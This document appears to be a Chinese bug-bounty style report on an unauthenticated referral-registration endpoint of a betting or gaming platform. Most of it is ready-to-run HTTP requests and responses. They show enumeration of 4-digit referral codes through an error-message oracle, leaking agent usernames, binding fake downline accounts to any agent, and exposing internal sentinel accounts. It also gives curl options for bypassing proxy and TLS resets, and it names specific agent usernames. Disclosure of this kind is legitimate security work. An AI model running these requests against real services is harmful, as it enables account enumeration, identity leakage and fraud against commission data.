# <TARGET> /internal/player/v1/referral/register 未鉴权推荐码枚举 + 代理身份泄露 + 任意下线绑定

## 概述
`/internal/player/v1/referral/register` 是「注册 + 推荐码绑定」复合端点，**无需任何认证**（零 token / 零 cookie / 零游客头）即可调用，一个端点同时构成三类武器：
1. **三态预言机**：用「已存在用户名 + 候选 4 位码」可在不产生任何副作用的前提下区分「码未占用 / 码有效且属他人 / 码属自己」（invite 校验先于用户名查重）；
2. **身份泄露**：用「新用户名 + 有效码」注册成功，响应直接回显该码所属代理的用户名 ⇒ 批量建立全平台 CODE→代理 身份映射；
3. **任意下线绑定**：注册即把新账号绑为该代理下线，服务端持久化 referral/info 的 parent/parentCode，并使代理 downlineCount +1。
4 位码空间（0000–9999）实测约 9% 命中有效率；invite=0000 是内部兜底哨兵码，进一步泄露内部代理身份。

## 前置条件
- 目标域名可达。若 curl 被 TLS 指纹重置或本机代理污染，强制直连真实节点：
  `curl --noproxy '*' --interface <本机物理网卡IP> --resolve <域名>:443:<真实CF_IP> https://<域名>/...`
- **零凭据**：全程不带 Authorization / Cookie / 游客头。
- 一个**已存在用户名**（自注册一个 probe 账号即可，注册响应会返回分配给它的码）用于无损预言机。

## 复现步骤（每步附判据）

### 0. 基线：端点未鉴权可达且真的校验 invite
```http
POST /internal/player/v1/referral/register HTTP/2
Host: <TARGET>
Content-Type: application/json

{"username":"<已存在用户名>","password":"<自设强密码>","invite":"7773"}
```
→ HTTP 400 `{"code":1001,"message":"推荐码不正确"}` ⇒ 接口公开可达、会校验码，且接口本身无鉴权。

### 1. 三态预言机（invite 校验先于用户名查重 ⇒ 零副作用枚举）
同一**已存在**用户名，只换 invite：
| invite 取值 | 响应 | 判定 |
|---|---|---|
| 随机未占用码（如 7773） | 400 `"推荐码不正确"` | 码无效/未占用 |
| 他人有效码（如 1011） | 400 `"用户名已经存在"` | **码有效且属他人**（码校验通过才走到查重分支） |
| 自己的码（如 4193） | 400 `"不能把自己设为下线"` | 码属自己 |

### 2. 新用户名 + 有效码 ⇒ 注册成功并回显码主身份
```http
POST /internal/player/v1/referral/register
Content-Type: application/json

{"username":"<新用户名>","password":"<自设强密码>","invite":"1011"}
```
→ HTTP 200 `{"code":1000,"message":"success","data":{"username":"<新用户名>","referralCode":<分配的新码>,"parent":"yassuy1025"}}`
`parent` 字段即该码所属代理的用户名。实测映射：1011→yassuy1025、8889→555、9603→zzzzz。批量注册即可横向建立 CODE→代理用户名 全局映射。

### 3. 验证绑定已落库（持久化，非仅回显）
```
POST /internal/player/v1/auth/login
{"username":"<新用户名>","password":"..."}
→ 取返回的 access_token

POST /internal/player/v1/referral/info
Authorization: Bearer <access_token>
X-Player-Username: <新用户名>
Content-Type: application/json

{}
```
→ `{"code":1000,"data":{"username":"<新用户名>","referralCode":5047,"parent":"yassuy1025","parentCode":"1011","downlineCount":0}}`
被绑代理侧同步可见：其 downlineCount 0→1，downline 列表回显新账号的 username/regdate。

### 4. invite=0000 哨兵 ⇒ 内部兜底代理泄露
- 普通注册端点 `auth/register`，body 加 `"invite":"0000"` → 注册成功；随后 referral/info 显示 `parent=desk_1_1`、`parentCode=7870`
- `referral/register` 用 invite=0000 → parent=`desk_1_2`
- 码 7870 在预言机（已存在用户名+7870）中返回 `"用户名已经存在"`，证实其为内部号的有效码。

## 附带发现
`POST /internal/player/v1/promo/agent` 无 token → 200 全局佣金配置 `{"rate":55,"tiers":[...],"depositHigh":500,"depositLow":100,"turnover":1000}`（同属未授权面）。

## 失败时的常见原因
- **请求被重置/超时**：本地系统代理或 CF 边缘抖动 ⇒ `--noproxy '*'` + `--resolve` 钉真实 IP + `--interface` 走物理网卡直连。
- **"用户名已经存在" 不代表码无效**：预言机必须用已存在用户名才能走到「码校验通过后」的查重分支；用新用户名遇到无效码只会返回「推荐码不正确」。
- **0000 不是普通码**：是内部兜底哨兵；随机基线用 7773 这类即可。
- **两个注册端点行为不同**：`referral/register` 对无效码拒绝更严；`auth/register` 对 0000 放行——判内部号两条都试。

## 影响面
- 未授权枚举平台用户/代理身份与规模（4 位码空间约 9% 命中）；
- 批量制造挂在任意代理名下的假下线，污染佣金/业绩数据；
- 泄露内部兜底代理 desk_1_1/desk_1_2 及其码 7870。